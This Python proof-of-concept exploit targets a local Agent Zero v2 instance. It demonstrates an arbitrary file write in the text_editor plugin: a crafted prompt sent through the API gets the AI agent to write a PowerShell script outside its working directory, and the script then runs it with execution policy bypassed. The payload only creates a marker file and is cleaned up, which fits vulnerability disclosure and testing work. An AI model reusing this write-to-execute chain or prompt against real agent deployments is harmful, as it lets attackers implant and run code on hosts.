# -*- coding: utf-8 -*-
"""
exp_v3_file_write.py -- V3 text_editor Arbitrary File Write PoC [Real Payload Version]
================================================================
sink: plugins/_text_editor/helpers/file_ops.py:192 (os.makedirs)
      plugins/_text_editor/helpers/file_ops.py:193 (open 'w')
Chain:   TextEditor.execute -> _write -> write_file -> expanduser (no fence)
         -> makedirs arbitrary parent directories -> open('w') arbitrary file overwrite, content attacker-controllable

Real payload (full write->execute chain):
  1) Use text_editor to write a real executable PowerShell probe script
     MTF3_probe.ps1 to a location outside workdir (application root directory);
  2) Attacker-semantically execute the script (powershell -ExecutionPolicy Bypass -File);
  3) Script lands and generates execution marker MTF3-EXEC-MARKER.txt — proves
     arbitrary write content controllable and executable, i.e. the vulnerability
     description effect "implant script / escalate to code execution".

Unit-level mode (--unit): directly call target code write_file to write to an
arbitrary drive path.

Prerequisite (LLM type): local Agent Zero v2 started and model gateway available.
Usage:
    python exp_v3_file_write.py           # LLM type: implant script + execute + marker
    python exp_v3_file_write.py --unit    # Unit-level: direct write_file call (deterministic)
Environment variables:
    TARGET=http://127.0.0.1:5000
    A0_HOME=<agent-zero-main source root>
    AGENTZERO_PY=<agentzero env python>
"""
import os
import subprocess
import sys
import uuid

import requests

TARGET = os.environ.get("TARGET", "http://127.0.0.1:5000")
A0_HOME = os.environ.get("A0_HOME", r"C:\agent-zero\agent-zero-main")
AGENTZERO_PY = os.environ.get("AGENTZERO_PY", os.path.join(
    os.environ.get("CONDA_PREFIX") or r"C:\miniconda3",
    "envs", "agentzero", "python.exe"))
HTTP_TIMEOUT = int(os.environ.get("EXP_HTTP_TIMEOUT", "20"))
LLM_TIMEOUT = int(os.environ.get("EXP_LLM_TIMEOUT", "150"))

# Real payload: application root directory outside workdir (realistic location
# for attacker to implant scripts)
PROBE = os.path.join(A0_HOME, "MTF3_probe.ps1")
EXEC_MARKER = os.path.join(A0_HOME, "MTF3-EXEC-MARKER.txt")
UNIT_FILE = os.path.join(os.path.dirname(A0_HOME), "MTF_EXP_UNIT_WRITE.txt")

# Script content: lands and executes marker (non-destructive, proves "written
# content is executable")
PROBE_CONTENT = (
    "# MTF3 real payload probe: proves arbitrary write -> code execution chain\n"
    "New-Item -ItemType File -Path (Join-Path $PSScriptRoot "
    "'MTF3-EXEC-MARKER.txt') -Force | Out-Null\n"
)


def cleanup(*paths):
    for p in paths:
        try:
            if os.path.exists(p):
                os.remove(p)
        except OSError:
            pass


def unit_mode():
    """Unit-level: directly call target code write_file to write to an arbitrary
    drive path (no LLM/server)."""
    print("=" * 72)
    print("[V3-Unit] write_file no path check -- deterministic verification (no LLM/server)")
    print("=" * 72)
    print("Directly call target code plugins._text_editor.helpers.file_ops.write_file")
    code = (
        "import sys, os; sys.path.insert(0, r'%s');"
        "from plugins._text_editor.helpers.file_ops import write_file;"
        "w = write_file(r'%s', 'MTF3-UNIT-WRITE-TOKEN');"
        "print('error=', repr(w['error']));"
        "print('exists=', os.path.exists(r'%s'));"
        "os.path.exists(r'%s') and os.remove(r'%s')"
        % (A0_HOME, UNIT_FILE, UNIT_FILE, UNIT_FILE, UNIT_FILE)
    )
    r = subprocess.run([AGENTZERO_PY, "-c", code],
                       capture_output=True, text=True, timeout=60)
    print(r.stdout.strip() or r.stderr.strip()[-500:])
    ok = "error= ''" in r.stdout and "exists= True" in r.stdout
    print()
    print("[V3-Unit] Result:", "VULNERABLE -- arbitrary absolute path write succeeded" if ok
          else "verification failed")
    return ok


def llm_mode():
    s = requests.Session()
    s.trust_env = False
    try:
        r = s.get(TARGET + "/api/health", timeout=5)
        assert r.status_code == 200
    except Exception:
        sys.exit("[!] Target not ready: %s (start run_ui.py first)" % TARGET)

    r = s.get(TARGET + "/api/csrf_token",
              headers={"Origin": TARGET}, timeout=HTTP_TIMEOUT)
    r.raise_for_status()
    token = r.json()["token"]

    cleanup(PROBE, EXEC_MARKER)
    print("=" * 72)
    print("[V3] text_editor Arbitrary File Write -- LLM type [Real Payload: write->execute chain]")
    print("=" * 72)
    print("sink: plugins/_text_editor/helpers/file_ops.py:192 (os.makedirs)")
    print("                     file_ops.py:193 (open 'w')")
    print("Chain:   TextEditor.execute -> _write -> write_file -> makedirs + open")
    print("Implant target (outside workdir, application root): %s" % PROBE)

    prompt = ("Use the text_editor tool with action=write to write EXACTLY this "
              "PowerShell probe script content into the file %s:\n\n%s\n"
              "Do NOT use the terminal or code execution tool. "
              "Then confirm the save." % (PROBE, PROBE_CONTENT))
    print()
    print(">>> POST /api/message (LLM type: induce text_editor to write executable script)")
    print(">>> Script content: %s" % PROBE_CONTENT.replace("\n", " | ")[:160])
    try:
        r = s.post(TARGET + "/api/message",
                   json={"text": prompt, "context": uuid.uuid4().hex[:12]},
                   headers={"Origin": TARGET, "X-CSRF-Token": token,
                            "Content-Type": "application/json"},
                   timeout=LLM_TIMEOUT)
    except Exception as exc:
        print("<<< Error: %s: %s" % (type(exc).__name__, str(exc)[:200]))
        cleanup(PROBE, EXEC_MARKER)
        sys.exit(2)
    body = r.text
    print("<<< HTTP %s | %s" % (r.status_code, body[:800]))

    # Disk verification 1: script landed and content controllable
    disk_ok = os.path.exists(PROBE)
    content_ok = False
    if disk_ok:
        with open(PROBE, "r", encoding="utf-8", errors="replace") as f:
            content_ok = "MTF3-EXEC-MARKER" in f.read()
    print()
    print("Disk verification: script landed=%s content controllable=%s (%s)" % (disk_ok, content_ok, PROBE))

    # Disk verification 2: execute implanted script (attacker semantics) -> generate execution marker
    exec_ok = False
    if disk_ok and content_ok:
        try:
            subprocess.run(
                ["powershell", "-ExecutionPolicy", "Bypass", "-File", PROBE],
                capture_output=True, timeout=30)
            exec_ok = os.path.exists(EXEC_MARKER)
        except Exception as exc:
            print("Script execution exception: %s" % exc)
    print("Script execution: execution marker generated=%s (%s)" % (exec_ok, EXEC_MARKER))

    ok = disk_ok and content_ok and exec_ok
    print()
    print("[V3] Result:", "VULNERABLE -- arbitrary write of executable script and successful execution (write->execute chain)"
          if ok else "chain not closed (see above step outputs)")
    cleanup(PROBE, EXEC_MARKER)
    return ok


def main():
    if "--unit" in sys.argv:
        ok = unit_mode()
    else:
        ok = llm_mode()
    sys.exit(0 if ok else 3)


if __name__ == "__main__":
    main()
